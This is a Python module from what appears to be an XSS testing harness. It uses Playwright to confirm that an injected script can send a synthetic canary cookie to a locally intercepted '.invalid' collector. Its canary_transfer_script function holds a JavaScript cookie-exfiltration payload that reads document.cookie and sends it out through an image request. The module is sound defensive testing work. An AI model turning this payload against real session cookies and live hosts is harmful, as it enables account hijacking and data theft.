"""Opt-in proof that XSS can transfer a synthetic, script-readable cookie.

The collector is a reserved ``.invalid`` origin. Every collector request is
intercepted and aborted before network I/O. The only accepted value is a fresh
cookie that this observer placed in its own browser context; session cookies
are never read, returned, or sent to the collector.

This module is deliberately separate from XSS verdicts. A caller must first
establish a same-run FAIL and supply a reviewed URL containing the fixed
``canary_transfer_script`` for its confirmed injection context.
"""

from __future__ import annotations

import re
from collections.abc import Callable, Mapping
from dataclasses import dataclass, field
from http.cookies import SimpleCookie
from pathlib import Path
from typing import Any
from urllib.parse import urlsplit, urlunsplit
from uuid import uuid4

from base_harness.auth_contract import CapturedCookie
from base_harness.config import PolicyConfig
from base_harness.redaction import mask_url

from ..common.request_budget import NetworkRequestBudget
from .browser_runtime import (
    BrowserObservationRequest,
    _browser_block_reason,
    _captured_browser_cookie_items,
    _external_request_headers,
    _origin,
    normalize_external_static_origin,
)

CANARY_COOKIE_NAME = "__xss_harness_canary"
CANARY_COLLECTOR_ORIGIN = "https://harness-canary.invalid"
CANARY_COLLECTOR_PATH = "/collect"
_CANARY_TOKEN = re.compile(r"[0-9a-f]{32}\Z")
_LIMITATION = (
    "This proves that JavaScript attempted to transfer a synthetic readable "
    "cookie to a request that was intercepted locally. It does not prove "
    "network delivery or theft of a real or HttpOnly session cookie."
)


def canary_transfer_script() -> str:
    """Return fixed JavaScript that reads only the observer's synthetic cookie."""
    return (
        "(()=>{const p=document.cookie.split('; ').find(x=>"
        "x.startsWith('__xss_harness_canary='));if(!p)return;"
        "const v=p.slice('__xss_harness_canary='.length);"
        "(new Image()).src='https://harness-canary.invalid/collect?proof='+"
        "encodeURIComponent(v)})()"
    )


@dataclass(frozen=True, slots=True)
class CanaryTransferRequest:
    baseline_url: str = field(repr=False)
    probe_url: str = field(repr=False)
    policy: PolicyConfig = field(repr=False)
    input_location: str = "query"
    auth_headers: Mapping[str, str] = field(default_factory=dict, repr=False)
    browser_cookies: tuple[CapturedCookie, ...] = field(default=(), repr=False, compare=False)
    timeout_s: float = 30.0
    max_requests: int = 128
    observation_window_ms: int = 2500
    external_static_origins: tuple[str, ...] = ()
    repeat_safe_read_paths: tuple[str, ...] = ()
    versioned_font_paths: tuple[str, ...] = ()
    network_budget: NetworkRequestBudget | None = field(default=None, repr=False, compare=False)


@dataclass(frozen=True, slots=True)
class CanaryTransferResult:
    status: str
    observation_complete: bool
    baseline_attempted: bool
    probe_attempted: bool
    reload_attempted: bool
    requests_seen: int
    blocked_requests: int
    limitation: str = _LIMITATION


class _CanaryRouteGate:
    """Policy gate and local collector interceptor; exposes no request URL."""

    def __init__(
        self, nonce: str, max_requests: int,
        network_budget: NetworkRequestBudget | None = None,
    ) -> None:
        if _CANARY_TOKEN.fullmatch(nonce) is None:
            raise ValueError("invalid canary token")
        self._nonce = nonce
        self.max_requests = max_requests
        self.phase = "baseline"
        self.seen: dict[str, bool] = {"baseline": False, "probe": False, "reload": False}
        self.requests_seen = 0
        self.blocked_requests = 0
        self.network_budget = network_budget

    def handle(self, route: Any, request: BrowserObservationRequest) -> None:
        self.requests_seen += 1
        target = route.request.url
        parts = urlsplit(target)
        # All traffic to the synthetic collector is aborted, including a
        # malformed query or method. No value is ever copied into diagnostics.
        if _origin(target) == _origin(CANARY_COLLECTOR_ORIGIN):
            valid = (
                self.requests_seen <= self.max_requests
                and route.request.method == "GET"
                and route.request.resource_type == "image"
                and parts.path == CANARY_COLLECTOR_PATH
                and parts.query == "proof=" + self._nonce
                and not parts.fragment
                and parts.username is None
                and parts.password is None
            )
            if valid:
                self.seen[self.phase] = True
            else:
                self.blocked_requests += 1
            route.abort()
            return
        reason = (
            "request_limit"
            if self.requests_seen > self.max_requests
            else _browser_block_reason(
                request,
                target,
                route.request.method,
                _origin(request.display_url),
                route.request.resource_type,
            )
        )
        if reason is not None:
            self.blocked_requests += 1
            route.abort()
            return
        if self.network_budget is not None and not self.network_budget.reserve("browser"):
            self.blocked_requests += 1
            route.abort()
            return
        if _origin(target) == _origin(request.display_url):
            route.continue_()
        else:
            route.continue_(
                headers=_external_request_headers(
                    route.request.headers,
                    frozenset(name.lower() for name in request.auth_headers),
                )
            )


def _classify_gate(gate: _CanaryRouteGate) -> str:
    if gate.blocked_requests or gate.seen["baseline"]:
        return "INCONCLUSIVE"
    if gate.seen["probe"] and gate.seen["reload"]:
        return "OBSERVED"
    if not gate.seen["probe"] and not gate.seen["reload"]:
        return "NOT_OBSERVED"
    return "INCONCLUSIVE"


def _validate(request: CanaryTransferRequest) -> None:
    if not 5 <= request.timeout_s <= 60:
        raise ValueError("timeout_s must be between 5 and 60")
    if type(request.max_requests) is not int or not 2 <= request.max_requests <= 128:
        raise ValueError("max_requests must be between 2 and 128")
    if (
        type(request.observation_window_ms) is not int
        or not 1000 <= request.observation_window_ms <= 5000
    ):
        raise ValueError("observation window must be between 1000 and 5000 ms")
    baseline = urlsplit(request.baseline_url)
    probe = urlsplit(request.probe_url)
    target = urlunsplit((baseline.scheme, baseline.netloc, baseline.path or "/", "", ""))
    if (
        request.input_location not in {"query", "fragment_query"}
        or not request.baseline_url
        or not request.probe_url
        or request.baseline_url == request.probe_url
        or _origin(request.baseline_url) is None
        or _origin(request.baseline_url) != _origin(request.probe_url)
        or baseline.path != probe.path
        or (request.input_location == "query" and (baseline.fragment or probe.fragment))
        or (
            request.input_location == "fragment_query"
            and (not baseline.fragment or not probe.fragment or baseline.query != probe.query)
        )
        or baseline.username is not None
        or probe.username is not None
        or mask_url(request.baseline_url) != request.baseline_url
        or mask_url(request.probe_url) != request.probe_url
        or target not in request.policy.repeat_safe_get_targets
        or request.policy.url_scope_error("url", request.baseline_url) is not None
        or request.policy.url_scope_error("url", request.probe_url) is not None
    ):
        raise ValueError("baseline and probe must be scoped, same-path GET URLs")
    if request.repeat_safe_read_paths:
        raise ValueError("canary observer does not accept dynamic browser read paths")
    if len(request.external_static_origins) > 4 or any(
        normalize_external_static_origin(origin) != origin
        or _origin(origin) == _origin(request.probe_url)
        for origin in request.external_static_origins
    ):
        raise ValueError("external browser assets need exact third-party HTTPS origins")
    if len(request.versioned_font_paths) > 8:
        raise ValueError("at most eight versioned font paths are allowed")
    for value in request.versioned_font_paths:
        parts = urlsplit(value)
        if (
            parts.scheme
            or parts.netloc
            or parts.fragment
            or parts.path not in request.policy.allowed_url_paths
            or Path(parts.path).suffix.lower() not in {".woff", ".woff2", ".ttf"}
            or re.fullmatch(r"v=[0-9]+(?:\.[0-9]+){0,3}", parts.query) is None
            or value != f"{parts.path}?{parts.query}"
        ):
            raise ValueError("font version must match an exact allowed path and numeric v")


def _add_browser_cookies(context: Any, request: CanaryTransferRequest, nonce: str) -> None:
    origin = urlsplit(request.probe_url)
    cookie_url = f"{origin.scheme}://{origin.netloc}/"
    auth_values = [
        value for name, value in request.auth_headers.items() if name.lower() == "cookie"
    ]
    if auth_values and request.browser_cookies:
        raise ValueError("browser cookies conflict with a raw Cookie header")
    cookies = SimpleCookie()
    for value in auth_values:
        cookies.load(value)
    if CANARY_COOKIE_NAME in cookies or any(
        cookie.name == CANARY_COOKIE_NAME for cookie in request.browser_cookies
    ):
        raise ValueError("authentication context already uses the canary cookie name")
    # A captured Cookie header does not carry its original HttpOnly flag.
    # Keep operator session cookies unreadable to probe JavaScript; only the
    # freshly generated synthetic canary is deliberately script-readable.
    items = (
        _captured_browser_cookie_items(request.browser_cookies, request.probe_url)
        if request.browser_cookies else [
            {"name": name, "value": morsel.value, "url": cookie_url, "httpOnly": True}
            for name, morsel in cookies.items()
        ]
    )
    items.append(
        {
            "name": CANARY_COOKIE_NAME,
            "value": nonce,
            "url": cookie_url,
            "httpOnly": False,
            "secure": origin.scheme == "https",
            "sameSite": "Lax",
        }
    )
    context.add_cookies(items)


def observe_canary_transfer(
    request: CanaryTransferRequest,
    *,
    token_factory: Callable[[], str] = lambda: uuid4().hex,
) -> CanaryTransferResult:
    """Observe an intercepted canary transfer after a caller-verified XSS FAIL.

    The caller remains responsible for building a context-specific payload and
    linking the baseline, probe, and prior FAIL to same-run evidence.
    """
    _validate(request)
    nonce = token_factory()
    gate = _CanaryRouteGate(nonce, request.max_requests, request.network_budget)
    try:
        from playwright.sync_api import sync_playwright
    except ImportError as exc:
        raise RuntimeError("Playwright is required for canary observation") from exc
    non_cookie = {
        name: value for name, value in request.auth_headers.items() if name.lower() != "cookie"
    }
    with sync_playwright() as playwright:
        try:
            browser = playwright.chromium.launch(headless=True, channel="chrome")
        except Exception as chrome_error:
            if not Path(playwright.chromium.executable_path).exists():
                raise RuntimeError("Chrome or Playwright Chromium unavailable") from chrome_error
            browser = playwright.chromium.launch(headless=True)
        try:
            context = browser.new_context(service_workers="block", extra_http_headers=non_cookie)
            _add_browser_cookies(context, request, nonce)
            if not hasattr(context, "route_web_socket"):
                raise RuntimeError("Playwright WebSocket routing is required")

            def block_websocket(websocket: Any) -> None:
                gate.requests_seen += 1
                gate.blocked_requests += 1
                websocket.close()

            context.route_web_socket("**/*", block_websocket)
            navigation_timeout_ms = max(1000, int(request.timeout_s * 1000 / 4))
            for phase, target in (
                ("baseline", request.baseline_url),
                ("probe", request.probe_url),
                ("reload", request.probe_url),
            ):
                gate.phase = phase
                browser_request = BrowserObservationRequest(
                    display_url=target,
                    probe_id="__xss_canary_probe",
                    observed_value="",
                    policy=request.policy,
                    auth_headers=request.auth_headers,
                    browser_cookies=request.browser_cookies,
                    max_requests=request.max_requests,
                    exact_display_or_queryless_get=True,
                    external_static_origins=request.external_static_origins,
                    versioned_font_paths=request.versioned_font_paths,
                )
                context.unroute("**/*")
                context.route(
                    "**/*", lambda route, current=browser_request: gate.handle(route, current)
                )
                # A new page forces a real GET even when DOM fragment URLs
                # differ only by hash. Closing it also prevents late requests
                # from one phase being credited to the next phase.
                page = context.new_page()
                try:
                    response = page.goto(
                        target, wait_until="domcontentloaded", timeout=navigation_timeout_ms
                    )
                    if (
                        response is None
                        or not 200 <= response.status < 300
                        or not (response.header_value("content-type") or "")
                        .lower()
                        .startswith("text/html")
                        or page.url != target
                    ):
                        raise RuntimeError("canary browser navigation incomplete")
                    page.wait_for_timeout(request.observation_window_ms)
                finally:
                    page.close()
            context.close()
        finally:
            browser.close()
    return CanaryTransferResult(
        status=_classify_gate(gate),
        observation_complete=gate.blocked_requests == 0,
        baseline_attempted=gate.seen["baseline"],
        probe_attempted=gate.seen["probe"],
        reload_attempted=gate.seen["reload"],
        requests_seen=gate.requests_seen,
        blocked_requests=gate.blocked_requests,
    )
